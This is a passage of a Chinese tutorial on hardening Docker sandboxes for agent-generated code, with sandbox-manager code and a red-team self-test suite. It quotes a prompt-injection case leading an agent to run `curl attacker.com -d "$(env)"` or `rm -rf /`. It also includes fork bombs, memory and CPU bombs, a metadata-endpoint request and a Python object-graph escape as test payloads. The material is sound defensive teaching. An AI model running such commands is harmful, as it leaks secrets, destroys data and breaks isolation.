---
id: container-sandbox
title: 容器加固与代码沙箱
titleEn: Hardened Container Sandbox
stage: 隔离观测层
stageEn: Sandbox & Tracing
stageOrder: 2
order: 2
prereqs: []
crossPrereqs: [linux-process-mem, container-primitives]
status: todo
deliverable: 搭建加固 Docker 沙箱服务并通过红队自测（拦住 Fork Bomb、内存炸弹、死循环与断网逃逸）
---

# 容器加固与代码沙箱

> **Agent Infra 最不可妥协的安全底线**：只要你的 Coding Agent 或数据分析 Agent 具备“生成并运行 Python/Shell 代码”的能力，你就必须把模型生成的所有代码一律视为**敌对不可信代码（Untrusted Adversarial Code）**。即便用户本人是善意的，只要 Agent 读了一个含隐藏 Prompt Injection 的网页、GitHub Issue 或 CSV 文件，模型就可能乖乖执行 `curl attacker.com -d "$(env)"` 或 `rm -rf /`。物理切分 **Reasoning Plane（控制/推理面）** 与 **Execution Plane（隔离执行面）**，是现代 Agent 平台的第一道生死防线。

## 0. 5 分钟零基础直觉（生活类比 + 极简可跑玩具）

- **一句话大白话本质**：只要让 AI 自己写代码并运行，就必须把代码关进“没钥匙、没外网、装了限时闹钟和容量上限”的防爆隔离间里跑，绝不能让它在宿主机裸奔。
- **生活类比**：化学实验课上拆未知来历的包裹，绝不会放在存放银行卡和身份证的办公桌上直接拆；而是放进无菌防爆手套箱（沙箱）里操作——箱子里不放任何私人物品（零密钥环境变量）、箱壁锁死不能伸手出去（路径牢笼 + 断网）、冒烟超时 2 秒自动断电（硬超时 + 输出截断）。
- **极简可跑玩具（17 行体验“路径牢笼 + 命令拦截 + 限时截断”）**：

```python
import os, subprocess, sys
from pathlib import Path

root = Path(".").resolve()
def check_path(req: str) -> Path:
    real = Path(os.path.realpath(root / req))
    if not real.is_relative_to(root):
        raise PermissionError(f"拦截路径逃逸: {req}")
    return real

for p in ("demo.py", "../secret.env"):
    try: print("放行:", check_path(p).name)
    except PermissionError as e: print("拦住:", e)

proc = subprocess.run([sys.executable, "-c", "print('A'*500)"], env={"PATH": os.environ.get("PATH", "")}, capture_output=True, text=True, timeout=1)
print(f"剥离宿主密钥并截断输出 -> len={len(proc.stdout[:40])}, preview={proc.stdout[:12]}...")
```

- **进入本节前记住这 3 个词**：
  1. **控制面 vs 执行面分离**：API Key 与数据库密码只留控制面，执行面沙箱里彻底零密钥。
  2. **路径牢笼与 `realpath`**：绝不能只查字符串 `".."` 或 `startswith`，必须穿透符号链接做 `is_relative_to` 核验。
  3. **四重资源封顶**：非特权用户 + 只读根文件系统 + 内存/进程数硬限额 + 断网与输出字节截断，全套配合防 Fork Bomb 与 OOM 反杀宿主机。

## 1. 为什么必须解决它？（第一性原理与真实痛点）

许多初学者图省事，在 Agent 主进程里直接 `subprocess.run(["python", "-c", code])` 或用 `exec()` 加 AST 过滤，这在生产中几乎等于把宿主机 `root` 权限拱手送人：

1. **凭据一键外泄（Credential Exfiltration）**：Agent 主进程环境变量里通常放着 `OPENAI_API_KEY`、`DATABASE_URL`、`AWS_SECRET_ACCESS_KEY` 或 `.git-credentials`。代码若与控制面同进程或同容器运行，一行 `os.environ` 就能偷走全公司密钥。
2. **宿主机资源打爆（DoS 级联宕机）**：模型写错递归或遇到恶意载荷触发 Fork Bomb `:(){ :|:& };:`、申请 16GB 内存触发宿主机 OOM Killer 误杀数据库、写死循环占满所有 CPU 核、或疯狂 `print()` 写爆宿主机磁盘。
3. **云内网横向移动（SSRF & IMDS 窃取）**：默认 `docker run` 容器自带桥接网络，容器内可直接访问宿主机内网 Redis/内网管理台，甚至直连云厂商元数据地址 `http://169.254.169.254/latest/meta-data/` 盗取宿主机 IAM 临时凭据。

```mermaid
flowchart LR
    subgraph CP["Reasoning Plane (控制面 · 持密钥/API)"]
        A["Agent Runtime / LLM Loop"]
        M["DockerSandboxManager (生命周期 + 巡检回收)"]
        A -->|"代码文本 / 文件字节流"| M
    end

    subgraph EP["Execution Plane (受限执行面 · 零密钥)"]
        C["Hardened Container (non-root + cap-drop=ALL)"]
        FS["Read-Only RootFS + tmpfs /workspace (128MB)"]
        RES["cgroups v2 限额 (CPU / Mem=Swap / PIDs=64)"]
        NET["默认 --network=none (或受控 Egress 代理白名单)"]
        C --- FS
        C --- RES
        C --- NET
    end

    M -->|"docker exec (限时 + 截断 stdout)"| C
    C -->|"exit_code + 截断输出 / Artifact"| M
```

## 2. 核心原理深挖

### 2.1 为什么 Python 进程内 `exec()` + AST 黑名单永远不能替代 OS 沙箱？

安全工程界有句名言：**黑名单沙箱必然被绕过**。Python 是高度动态的语言，即便用 AST 禁止了 `import`、`eval`、`open` 和下划线属性：

- **对象图逃逸**：通过 `().__class__.__bases__[0].__subclasses__()` 可遍历内存中加载的所有类（如 `os._wrap_close`、`warnings.catch_warnings`），间接拿到 `__builtins__` 与系统调用能力；
- **C 扩展与字节码逃逸**：构造自定义 `code` 对象、滥用 `format_map` / 异常处理帧 `tb_frame.f_globals`、甚至借助已导入的 `numpy`/`ctypes` 直接操作内存指针；
- **完全无资源隔离**：Python 进程内无法真正拦住 `a = "x" * (10**10)` OOM 崩溃或 C 扩展死循环（甚至无视 `signal` 与 GIL 调度）。

因此，**隔离边界必须下沉到操作系统内核（Linux Namespaces + cgroups v2 + Capabilities + Seccomp）乃至硬件虚拟化层（MicroVM）**。

### 2.2 Docker / `runc` 生产级加固参数矩阵

默认 `docker run python:3.11` 极不安全（默认以容器内 `root` 运行、保留 14 项 Linux Capabilities、可无限分配内存和进程、可写文件系统且直通外网与内网）。生产代码沙箱必须全量启用以下防线：

| 攻击向量 | 加固参数 | 底层内核机制与避坑细节 |
| :--- | :--- | :--- |
| 权限提升 / 文件破坏 | `--user 65534:65534` + `--cap-drop=ALL` + `--security-opt=no-new-privileges:true` | 以 `nobody` 非特权用户运行，剥离全部 41 项 Capabilities，阻断 `setuid` 二进制提权 |
| 根文件系统篡改 / 磁盘写爆 | `--read-only` + `--tmpfs /workspace:rw,noexec,nosuid,size=128m` + `--tmpfs /tmp:rw,noexec,nosuid,size=64m` | 镜像层只读；仅在内存盘开放有容量上限的工作区（注意若需编译运行二进制，`/workspace` 可按需去掉 `noexec` 但必须保留 `nosuid,nodev`） |
| Fork Bomb 耗尽进程表 | `--pids-limit=64` | 通过 cgroups `pids.max` 限制容器内进程+线程总数（PyTorch/NumPy 多线程场景可放宽至 `128~256` 并配 `OMP_NUM_THREADS=2`） |
| 内存炸弹 & Swap 抖动 | `--memory=256m --memory-swap=256m` | **关键坑点**：若只设 `--memory=256m`，Docker 默认把 `--memory-swap` 设为 2 倍（512m），容器会狂刷宿主机 Swap 拖慢整机；两者相等才真正禁用 Swap |
| CPU 死循环饿死宿主机 | `--cpus=1.0`（或 `--cpu-quota`） | 通过 CFS 带宽控制限制时间片配额，配合外层强制超时 `kill` |
| SSRF / 密钥外传 / 挖矿 | `--network=none` | 彻底移除容器网络命名空间内除 `lo` 外的全部网卡；需 `pip install` 时必须走独立受控 Egress HTTP Proxy（域名白名单 + 显式封禁 RFC1918 私有网段与 `169.254.0.0/16`） |
| 内核攻击面收缩 | 默认 Seccomp Profile（或定制白名单） | 拦截约 44+ 个危险系统调用（如 `bpf`、`ptrace`、`mount`、`unshare`），降低共享内核逃逸概率 |

### 2.3 有状态会话沙箱 vs 无状态单次执行与生命周期治理

- **Ephemeral（单次即弃）**：每次工具调用起新容器、执行完毕立刻 `docker rm -f`。隔离最干净、无状态污染，但冷启动开销大，适合低频确定性单测。
- **Session-Scoped（会话级复用）**：一次 Agent Run 对应一个常驻沙箱（主进程为 `sleep infinity`），Agent 通过多次 `docker exec` 逐步装包、改代码、跑测试，工作区 `/workspace` 状态自然延续（类似 E2B / Claude Code Interpreter）。
- **必须配套的三项防泄漏机制**：
  1. **输出硬截断**：代码里 `while True: print("A"*10000)` 若全量读入控制面内存会反杀 Agent 宿主机进程，必须按字节流边读边截断（如上限 64KB）并及时终止超限进程。
  2. **双保险超时强杀**：`asyncio.timeout` 到期后不仅要杀掉宿主机上的 `docker exec` 客户端，更要保证容器内遗留的子进程不会变成僵尸后台常驻（必要时直接标记沙箱污染并重建）。
  3. **Idle TTL 后台巡检 + Docker Label 标记**：给所有沙箱打上 `--label managed_by=agent_sandbox`，后台巡检器定期回收空闲超时（如 5 分钟无操作）或超最大存活时间（如 30 分钟）的容器，服务重启启动时先清扫遗留孤儿容器。

## 3. 工程实战与最小可运行代码

下面实现一个生产级加固的异步 **`DockerSandboxManager`**（使用 `asyncio.create_subprocess_exec` 严格参数数组调用，彻底杜绝 Shell 注入，支持会话生命周期、输出字节上限截断、空闲自动回收与内置红队 5 项自测）：

```python
import asyncio
import base64
import time
import uuid
from dataclasses import dataclass, field


@dataclass
class ExecResult:
    exit_code: int
    stdout: str
    stderr: str
    timed_out: bool = False
    truncated: bool = False
    elapsed_ms: float = 0.0


@dataclass
class SandboxSession:
    session_id: str
    container_name: str
    created_at: float = field(default_factory=time.time)
    last_active: float = field(default_factory=time.time)


class DockerSandboxManager:
    """加固型异步 Docker 代码沙箱管理器（Reasoning/Execution Plane 物理分离）。"""

    def __init__(
        self,
        image: str = "python:3.11-slim",
        memory_mb: int = 256,
        cpus: str = "1.0",
        pids_limit: int = 64,
        idle_ttl_s: float = 300.0,
        max_output_bytes: int = 64 * 1024,
    ):
        self.image = image
        self.memory_mb = memory_mb
        self.cpus = cpus
        self.pids_limit = pids_limit
        self.idle_ttl_s = idle_ttl_s
        self.max_output_bytes = max_output_bytes
        self.sessions: dict[str, SandboxSession] = {}
        self._reaper_task: asyncio.Task[None] | None = None

    async def _run_cli(self, *args: str, timeout: float = 30.0) -> tuple[int, bytes, bytes, bool]:
        proc = await asyncio.create_subprocess_exec(
            *args,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        try:
            out, err = await asyncio.wait_for(proc.communicate(), timeout=timeout)
            return proc.returncode or 0, out, err, False
        except TimeoutError:
            proc.kill()
            await proc.wait()
            return -1, b"", b"Execution timed out", True

    async def create_session(self) -> SandboxSession:
        sid = uuid.uuid4().hex[:12]
        cname = f"agent-sbx-{sid}"
        mem = f"{self.memory_mb}m"
        cmd = [
            "docker", "run", "-d", "--rm", "--name", cname, "--label", "managed_by=agent_sandbox",
            "--user", "65534:65534", "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
            "--read-only", "--workdir", "/workspace", "--network=none",  # 只读根文件系统 + 完全断网
            "--tmpfs", "/workspace:rw,nosuid,nodev,size=128m",
            "--tmpfs", "/tmp:rw,noexec,nosuid,nodev,size=64m",
            f"--cpus={self.cpus}", f"--memory={mem}", f"--memory-swap={mem}", f"--pids-limit={self.pids_limit}",
            "-e", "PYTHONDONTWRITEBYTECODE=1", "-e", "HOME=/tmp",
            self.image, "sleep", "infinity",
        ]
        rc, _, err, _ = await self._run_cli(*cmd, timeout=20.0)
        if rc != 0:
            raise RuntimeError(f"Failed to start sandbox {cname}: {err.decode(errors='replace')}")
        sess = SandboxSession(session_id=sid, container_name=cname)
        self.sessions[sid] = sess
        return sess

    async def write_file(self, session_id: str, rel_path: str, content: bytes) -> None:
        if ".." in rel_path or rel_path.startswith("/"):
            raise ValueError("Path traversal rejected")
        b64 = base64.b64encode(content).decode("ascii")
        py = (
            "import base64, pathlib; "
            f"p = pathlib.Path('/workspace') / {rel_path!r}; "
            "p.parent.mkdir(parents=True, exist_ok=True); "
            f"p.write_bytes(base64.b64decode({b64!r}))"
        )
        res = await self.exec_cmd(session_id, ["python3", "-c", py], timeout=10.0)
        if res.exit_code != 0:
            raise RuntimeError(f"write_file failed: {res.stderr}")

    async def exec_cmd(self, session_id: str, command: list[str], timeout: float = 10.0) -> ExecResult:
        sess = self.sessions[session_id]
        sess.last_active = time.time()
        t0 = time.perf_counter()
        # 用容器内 timeout 包裹，确保宿主机超时后容器内孤儿进程也被 SIGKILL
        inner_timeout = max(1, int(timeout))
        full_cmd = ["docker", "exec", sess.container_name, "timeout", "-s", "KILL", str(inner_timeout), *command]
        rc, out, err, timed_out = await self._run_cli(*full_cmd, timeout=timeout + 2.0)
        truncated = len(out) > self.max_output_bytes or len(err) > self.max_output_bytes
        if rc == 137 and not timed_out and (time.perf_counter() - t0) >= inner_timeout - 0.2:
            timed_out = True
        return ExecResult(
            exit_code=rc,
            stdout=out[: self.max_output_bytes].decode(errors="replace"),
            stderr=err[: self.max_output_bytes].decode(errors="replace"),
            timed_out=timed_out,
            truncated=truncated,
            elapsed_ms=round((time.perf_counter() - t0) * 1000, 1),
        )

    async def destroy_session(self, session_id: str) -> None:
        sess = self.sessions.pop(session_id, None)
        if sess:
            await self._run_cli("docker", "rm", "-f", sess.container_name, timeout=10.0)

    def start_reaper(self, interval_s: float = 30.0) -> None:
        async def _loop() -> None:
            while True:
                await asyncio.sleep(interval_s)
                now = time.time()
                expired = [sid for sid, s in self.sessions.items() if now - s.last_active > self.idle_ttl_s]
                for sid in expired:
                    await self.destroy_session(sid)

        self._reaper_task = asyncio.create_task(_loop())


async def run_redteam_suite() -> None:
    mgr = DockerSandboxManager(memory_mb=128, pids_limit=32)
    sess = await mgr.create_session()
    try:
        tests = [
            ("1_normal_py", ["python3", "-c", "print(sum(range(100)))"], 5.0),
            ("2_readonly_etc", ["sh", "-c", "touch /etc/pwned"], 5.0),
            ("3_fork_bomb", ["sh", "-c", "f(){ f|f& }; f"], 4.0),
            ("4_oom_bomb", ["python3", "-c", "x = bytearray(256 * 1024 * 1024)"], 5.0),
            ("5_cpu_loop", ["python3", "-c", "while True: pass"], 2.0),
            ("6_net_escape", ["python3", "-c", "import urllib.request; urllib.request.urlopen('http://169.254.169.254', timeout=2)"], 4.0),
        ]
        for name, cmd, ttl in tests:
            res = await mgr.exec_cmd(sess.session_id, cmd, timeout=ttl)
            print(f"[{name:<15}] exit={res.exit_code:<4} timeout={str(res.timed_out):<5} ms={res.elapsed_ms:<7} err={res.stderr.strip()[:70]}")
    finally:
        await mgr.destroy_session(sess.session_id)


if __name__ == "__main__":
    asyncio.run(run_redteam_suite())
```

## 4. 融通精讲：开源书 × 公开课 × 标杆源码 × 论文合流

### 4.1 多源知识融通（统一视角与关键洞察）

将 **OWASP 容器安全验证标准（CSVS）**、**`OpenHands/OpenHands`**、**`google/gvisor`** 与 **`opensandbox-group/OpenSandbox`** 融通到一个统一的威胁模型里，就会发现生产级代码沙箱并不是“往 `docker run` 里背诵一堆命令行参数”，而是围绕**四道正交安全边界**做纵深防御（Defense in Depth）：

1. **控制面 / 执行面物理切分（Reasoning vs Execution Plane）**：Agent 推理循环、API 密钥与业务数据库凭据只留在宿主机控制面；容器内部只运行无特权、零密钥的执行守护进程（OpenHands 的 `ActionExecutionServer` 或 OpenSandbox 的 `execd`），两者仅通过受限的 RPC/HTTP 协议交换指令与截断后的 Observation。
2. **宿主机内核攻击面收缩（Syscall Interception）**：标准 `runc` 容器靠 Linux Namespaces + cgroups v2 + Seccomp 限制资源与权限，但仍把宿主机 Linux 内核的 300+ 系统调用直接暴露给恶意代码；**`google/gvisor`（`runsc`）** 在不依赖 KVM 硬件虚拟化的前提下，通过用户态内核 **Sentry** 截获并重实现系统调用、独立进程 **Gofer** 代理文件系统访问，将落到宿主机内核的系统调用压缩至极小集合（约 50~70 个受严密过滤的基础 Syscall）。
3. **进程树与资源确定性回收（No Orphan Processes）**：模型生成的脚本经常 `fork()` 后台守护进程或触发死锁；仅杀死宿主机侧的 `docker exec` 客户端绝不会杀死容器内的孙子进程。必须依赖 **PID Namespace + 进程组 `killpg(-pgid, SIGKILL)` + cgroups `pids.max` / `memory.swap.max=0`** 实现容器内进程树的一网打尽。
4. **出网治理与无密钥注入（Egress Policy + Credential Brokering）**：高安全沙箱绝不把 `GITHUB_TOKEN` 或 `OPENAI_API_KEY` 塞进容器 `env`；而是由类似 OpenSandbox **Credential Vault / Outbound Proxy** 在控制面边界拦截出向 HTTP 请求，校验域名白名单与 DNS 解析后的目标 IP（封死 RFC1918 与 `169.254.169.254` IMDS），仅在发往受信任端点时由边界代理动态注入鉴权头，做到**沙箱内代码永远看不见原始明文密钥**。

| 维度 | `OpenHands/OpenHands` | `google/gvisor` (`runsc`) | `opensandbox-group/OpenSandbox` |
| :--- | :--- | :--- | :--- |
| **定位层级** | 面向 SWE Agent 的有状态容器运行时与并发编排 | OCI 兼容用户态内核安全沙箱运行时 | 面向通用 AI Agent 的多后端沙箱平台与出网治理层 |
| **执行通信方式** | 宿主机 `ActionExecutionClient` $\leftrightarrow$ 容器内 FastAPI `ActionExecutionServer` | 透明替换 Docker/containerd 的 `runc`（`--runtime=runsc`） | Control Plane 管生命周期 + 容器内 `execd` 数据面直连执行 |
| **核心安全边界** | 非特权容器 + 隔离工作区卷 + 超时进程树回收 | **Sentry** 用户态拦截 Syscall + **Gofer** 隔离文件访问 | 支持 `runc` / `gVisor` / Kata-Firecracker + **Egress 策略 + Credential Vault** |
| **典型瓶颈与取舍** | 仍依赖底层容器运行时隔离；高并发评测需缓存分层镜像 | 高频小文件读写与编译（如 `git`、`pytest`、Rust 编译）存在 2~5× Syscall 转发开销 | 平台层编排组件比裸 `docker` 重，但把密钥代理与网络策略从业务代码彻底解耦 |

### 4.2 标杆源码深度拆解（模块路径、核心机制与工程取舍）

#### 1) `OpenHands/OpenHands`：Action Execution Server、进程树回收与 32+ 并发 SWE-bench 容器编排

- **核心模块路径**：
  - `openhands/runtime/action_execution_server.py`：运行在沙箱容器内部的 FastAPI 服务端（`ActionExecutionServer`），统一暴露 `/execute_action`、`/alive`、`/upload_file` 等端点。
  - `openhands/runtime/impl/action_execution/action_execution_client.py` 与 `openhands/runtime/impl/docker/docker_runtime.py`：宿主机侧 `ActionExecutionClient` 与 Docker 生命周期管理。
  - `openhands/runtime/utils/bash.py`（基于 `tmux` / `libtmux` 的有状态持久化 Shell 会话）与 `openhands/runtime/builder/docker.py`（两阶段镜像构建缓存）。
- **核心机制与工程取舍**：
  - **为什么不用裸 `docker exec` 而要在容器内常驻 `ActionExecutionServer`？** Coding Agent 需要在一个会话内保持环境变量、`cd` 工作目录、后台启动的测试服务器、Python 虚拟环境乃至 Jupyter/IPython 内核状态；同时还要并发执行文件编辑与浏览器动作。容器内常驻 FastAPI 服务端把 Bash（持久化会话）、IPython、文件系统与浏览器封装为统一的 **Action $\to$ Observation** 协议，把单次命令调度的 IPC 延迟压到毫秒级。
  - **超时与进程组清理**：当 Agent 在 Bash 中启动了失控循环或嵌套子进程时，运行时在独立进程组/会话内追踪命令行状态机（通过唯一 PS1 边界标记判定命令是否结束），超时后先发 `Ctrl-C (SIGINT)` 尝试保留上下文并抓取部分输出，若阻塞不退出则升级到对整个进程组发送 `SIGKILL` 乃至重建子 Shell，防止僵尸进程占死 `pids.max`。
  - **32+ 并发 SWE-bench 容器编排**：在并行跑数百道 SWE-bench 仓库任务时，OpenHands 采用「Base 仓库镜像（预装各项目历史 Python 依赖）+ 轻量 OpenHands Runtime 叠加层（仅含 `action_execution_server` 与依赖）」的**内容哈希分层镜像缓存**，把每个任务的启动耗时从数分钟构建压缩至秒级拉起，并为每个容器动态绑定独立宿主机端口与只属于该实例的 `/workspace` 隔离挂载点。

#### 2) `google/gvisor`：`runsc`、Sentry 用户态内核与 Gofer 文件系统代理

- **核心模块路径**：
  - `runsc/`：实现 OCI Runtime Spec，可直接配置进 Docker `daemon.json` 以 `--runtime=runsc` 无缝替代 `runc`。
  - `pkg/sentry/`（`pkg/sentry/syscalls/linux/`、`pkg/sentry/kernel/`、`pkg/sentry/platform/systrap/`）：Go 语言编写的用户态 Linux 内核，覆盖 200+ 常用 Linux 系统调用语义与虚拟内存/进程调度/TCP-IP 网络栈（`netstack`）。
  - `pkg/sentry/fsimpl/gofer/` 与 `runsc/fsgofer/`：独立的文件系统代理进程 **Gofer**，通过 9P / LISAFS 协议在 Unix Domain Socket 上向 Sentry 提供受限的文件读写能力。
- **工程机制与取舍**：
  - 当沙箱内不可信 Python 代码调用 `open("/etc/passwd")` 或 `socket()` 时，**Systrap** 平台利用高效的用户态信号/共享内存快速路径拦截该 Syscall，不让它触达宿主机内核，而是转交给 **Sentry** 在用户态内存结构里模拟执行；即便攻击者利用漏洞攻破了 Sentry 进程本身，Sentry 进程仍被 Seccomp-BPF 锁死在极小系统调用白名单内且无直接宿主机文件系统访问权（所有磁盘 IO 必须经 Gofer 校验路径白名单）。
  - **核心代价**：纯 CPU 计算接近原生（因为指令直接在 CPU 执行，无需二进制翻译），但遇到密集文件元数据操作（如 `pip install` 解压数千小文件、`git status` 遍历大仓库）时，每次 `stat/open/read` 都要穿过 `App -> Sentry -> Gofer -> Host Kernel` 四跳上下文切换，耗时显著高于 `runc` 或 Firecracker。

#### 3) `opensandbox-group/OpenSandbox`：生命周期 API、出网策略与无密钥代理

- **核心模块路径与架构设计**：
  - **Lifecycle Control Plane（`~/.sandbox.toml` 驱动）**：向上暴露标准化创建/续期/暂停/销毁 API，向下解耦 Docker（`runc` / `gVisor`）与 Kubernetes 后端。
  - **In-Sandbox Data Plane（`execd`）**：类似 OpenHands 的执行守护进程，但采用轻量静态编译服务直连执行命令、文件上传下载与端口转发，减少镜像侵入。
  - **Outbound Security & Credential Vault**：将「出网域名/CIDR 策略」与「密钥托管」从沙箱容器剥离至控制面代理层——沙箱内仅看到占位符或受限代理地址，彻底消除 Prompt Injection 经由 `env` / `/proc/self/environ` 窃取生产 API Key 的风险。

### 4.3 核心论文精要与复现桥梁

- **核心论文 — OpenHands（Wang et al., ICLR 2025, `arXiv:2407.16741`）**：*OpenHands: An Open Platform for AI Software Developers as Generalist Agents*
  - **解决的核心问题**：早期 Coding Agent 评测脚本各自手写脆弱的本地子进程或硬编码容器，既缺乏统一的安全隔离执行协议，又难以跨软件工程、网页浏览与数据分析多领域复用同一套可复现评测底座。
  - **核心架构贡献**：提出 **事件驱动架构（EventStream）+ 客户端/服务端沙箱运行时（Client-Server Sandbox Runtime）**：Agent 的全部意图统一抽象为类型化不可变 `Action`（如 `CmdRunAction`、`IPythonRunCellAction`、`FileEditAction`、`BrowseURLAction`），经由 `EventStream` 异步投递至隔离 Docker 内的 `ActionExecutionServer` 执行并产生 `Observation` 回流，实现 Agent 推理逻辑与底层容器基础设施的彻底解耦。
  - **SWE-bench 可复现评测验证**：论文依托该隔离运行时在 SWE-bench Verified、WebArena、GAIA 等 15 个基准上实现统一评测；其容器分层构建与只读基础镜像设计保证了 32+ 并发评测下结果完全可复现、无跨任务环境污染。
  - **本地最小复现切入点**：将本节 Lab 1 加固的 `DockerSandboxManager` 与 OpenHands 的 Client-Server 架构和极简 `SWE-agent/mini-swe-agent`（仅 ~100 行纯 Bash 循环）在本地 5 道 Python 修复任务上做横向对照——量化记录「单次 `docker exec` 启停开销 vs 常驻守护进程开销」、红队 6 项载荷拦截率，以及开启 `--runtime=runsc`（若在 Linux 环境）前后跑同一套 `pytest` 的耗时倍率。
- **跨阶段衔接**：
  - 底层 Linux 隔离原语（Namespaces / cgroups v2 / Seccomp / OverlayFS）回顾见阶段 0 [container-primitives](/notes/00-foundations/container-primitives/)；
  - 工具层入参校验、权限审批与出网白名单契约见阶段 1 [tool-gateway](/notes/01-agent-infra-basics/tool-gateway/)（与本节容器隔离构成控制面+执行面双层防线）；
  - 当业务进入公有云多租户场景、无法接受共享宿主机内核风险且必须把重依赖沙箱冷启动压进百毫秒时，立即进入下一节 [microvm-warmpool](/notes/02-agent-infra-advanced/microvm-warmpool/)。

### 4.4 融通溯源速查（按需深挖）

| 类型 | 来源 | 已融通的核心要点 | 按需深挖入口 |
| :--- | :--- | :--- | :--- |
| 顶会论文 & 源码 | OpenHands (ICLR 2025, `arXiv:2407.16741`) · `OpenHands/OpenHands` | Client-Server 沙箱架构、`ActionExecutionServer`、进程组超时清理、32+ 并发 SWE-bench 分层镜像编排 | [ICLR '25 Paper](https://arxiv.org/abs/2407.16741) · [`action_execution_server.py`](https://github.com/OpenHands/OpenHands/blob/main/openhands/runtime/action_execution_server.py) |
| 标杆源码 | `google/gvisor` (`runsc`) | 用户态 Go 内核 Sentry + Gofer 文件代理、Systrap 系统调用拦截、无 KVM 场景下收缩宿主机内核攻击面与 IO 代价 | [`google/gvisor`](https://github.com/google/gvisor) · [gVisor Architecture](https://gvisor.dev/docs/architecture_guide/intro/) |
| 标杆源码 | `opensandbox-group/OpenSandbox` | Control Plane / `execd` Data Plane / Outbound Security 三面分离、Egress 策略与 Credential Vault 无明文密钥代理 | [`opensandbox-group/OpenSandbox`](https://github.com/opensandbox-group/OpenSandbox) |
| 安全基线 | OWASP Container Security Verification Standard (CSVS) | 非特权 UID、Capabilities 全剥离、`no-new-privileges`、只读根文件系统与 cgroups v2 防 DoS 基线 | [OWASP CSVS](https://github.com/OWASP/Container-Security-Verification-Standard) |

## 5. 知识掌握清单
- [ ] 能阐明 Reasoning Plane 与 Execution Plane 分离的第一性原理，以及为何 Prompt Injection 会直接升级为 RCE
- [ ] 能用具体绕过案例（对象图反射、C 扩展、OOM）反驳“Python 进程内 `exec()` + AST 黑名单”方案
- [ ] 熟背并能解释全套 Docker 加固参数：`--user`、`--cap-drop=ALL`、`no-new-privileges`、`--read-only`、`--tmpfs`、`--pids-limit`、`--network=none`
- [ ] 理解为什么必须同时设置 `--memory` 与相等的 `--memory-swap`，避免宿主机 Swap 抖动雪崩
- [ ] 能设计安全联网沙箱架构：容器仅连隔离内网桥，经受控 Egress 代理实施域名白名单 + 封禁私有 IP 与 IMDS
- [ ] 掌握有状态会话沙箱的三大防泄漏机制：stdout/stderr 字节截断、容器内进程树双保险强杀、Idle TTL 自动回收
- [ ] 清楚标准 Docker/`runc` 容器的根本局限（共享宿主机 Linux 内核），明白何时必须升级到下一节的 gVisor 或 MicroVM

## 6. 本地动手 Lab
> **Kata 快速开练（红→绿 TDD）**：打开 `./labs/exercise.py` 补全 `# TODO(Kata)`，运行 `python scripts/run-labs.py --node container-sandbox` 验证（参考实现 `--mode solution --no-record`，故障演练 `--mode bugs`）。

### Lab 1：实现生产级 `DockerSandboxManager` 与 HTTP/MCP 封装
1. 在 `./labs/sandbox_manager.py` 中完善上文代码：补充 `read_file()`（同样校验路径穿越并限制最大读取字节数）、启动时自动清理残留 `managed_by=agent_sandbox` 孤儿容器、以及把 stdout/stderr 读取改为增量流式限长（防止 `proc.communicate()` 在输出尚未结束前就把宿主机内存撑爆）。
2. 为其包一层极简工具接口（如 `run_python(session_id, code)`），测试 Agent 在同一 `session_id` 下连续执行“写入 `data.csv` → 跑 `pandas` 处理 → 读取生成图表路径”的有状态工作流，确认 120s 无操作后容器被 Reaper 自动销毁（`docker ps -a` 无残留）。
3. **常见坑点**：Windows/macOS 桌面端跑 Docker Desktop 时注意 `--tmpfs` 权限位（`uid=65534,gid=65534`），否则 `nobody` 用户在 `/workspace` 下可能报 `Permission denied`；遇到时可改为 `--tmpfs /workspace:rw,nosuid,nodev,size=128m,mode=1777`。

### Lab 2：红队 6 项攻击载荷自测与受控 Egress 代理验证
1. 编写 `./labs/redteam_sandbox_test.py`，逐项向沙箱发射以下 6 类恶意载荷并自动断言全部被安全拦住、宿主机零影响且容器无泄漏：① Fork Bomb `:(){ :|:& };:`；② 512MB 内存炸弹（断言退出码 `137` OOMKilled）；③ `while True: pass` 死循环（断言 2 秒内强制返回）；④ 无限标准输出炸弹 `while True: print("X"*4096)`（断言控制面内存平稳且标记 `truncated=True`）；⑤ 写 `/etc/passwd` 与读宿主机环境变量；⑥ 尝试连接公网与 `http://169.254.169.254`。
2. 进阶加分：创建一个 `--internal` Docker 网络并挂一个极简 Python Egress 代理容器，仅放行 `pypi.org` / `files.pythonhosted.org`，验证沙箱内可以 `pip install` 轻量纯 Python 包，但请求 `127.0.0.1`、宿主机局域网 IP 和 `169.254.169.254` 一律返回 `403 Forbidden`。

## 7. 过关自检题（含折叠参考要点）

1. **为什么在 Python 进程内用 `exec()` 配合 AST 禁用 `import os`、`eval`、`open`，永远不能替代 OS/容器级沙箱？**

<details>
<summary>参考思路与关键要点</summary>

- **动态语言逃逸防不胜防**：Python 的一切皆对象机制允许通过 `().__class__.__mro__[1].__subclasses__()`、异常栈帧 `f_globals`、格式化字符串或已导入的 C 扩展模块重新拿到文件读写与进程执行权限。
- **零资源与故障隔离**：进程内沙箱无法限制内存上限（申请大数组会直接让宿主机进程 OOM 崩溃）、无法中断卡死在 C 层（如正则回溯或矩阵运算）的 CPU 死循环，也无法与 Agent 主进程的环境变量密钥隔离。

</details>

2. **在 `docker run` 中设置了 `--memory=256m` 却没有配合设置 `--memory-swap=256m`，容器遭遇内存炸弹时宿主机实际上会发生什么？**

<details>
<summary>参考思路与关键要点</summary>

- **隐式翻倍 Swap**：在 Docker 默认行为下，省略 `--memory-swap` 时总内存+Swap 上限会自动设为 `--memory` 的 2 倍（即允许额外使用 256MB 磁盘 Swap）。
- **磁盘 IO 抖动波及全机**：恶意代码触发大量匿名页换入换出，会把宿主机磁盘 IOPS 与内核页回收线程（`kswapd`）打满，拖慢同机部署的其他正常沙箱和 Agent 控制面服务。只有显式设 `--memory-swap` 等于 `--memory`，超限时才会立刻由 cgroups OOM Killer 干脆利落地 `SIGKILL` 容器内超限进程（退出码 `137`）。

</details>

3. **如果业务需要 Agent 沙箱能联网执行 `pip install` 或抓取文档，如何防止它通过 SSRF 探测宿主机内网服务或云厂商元数据接口？**

<details>
<summary>参考思路与关键要点</summary>

- **切忌直接放开默认桥接网络**：默认网桥允许容器直连宿主机网关 IP、内网数据库与 `169.254.169.254`（AWS/GCP/阿里云 IMDS）。
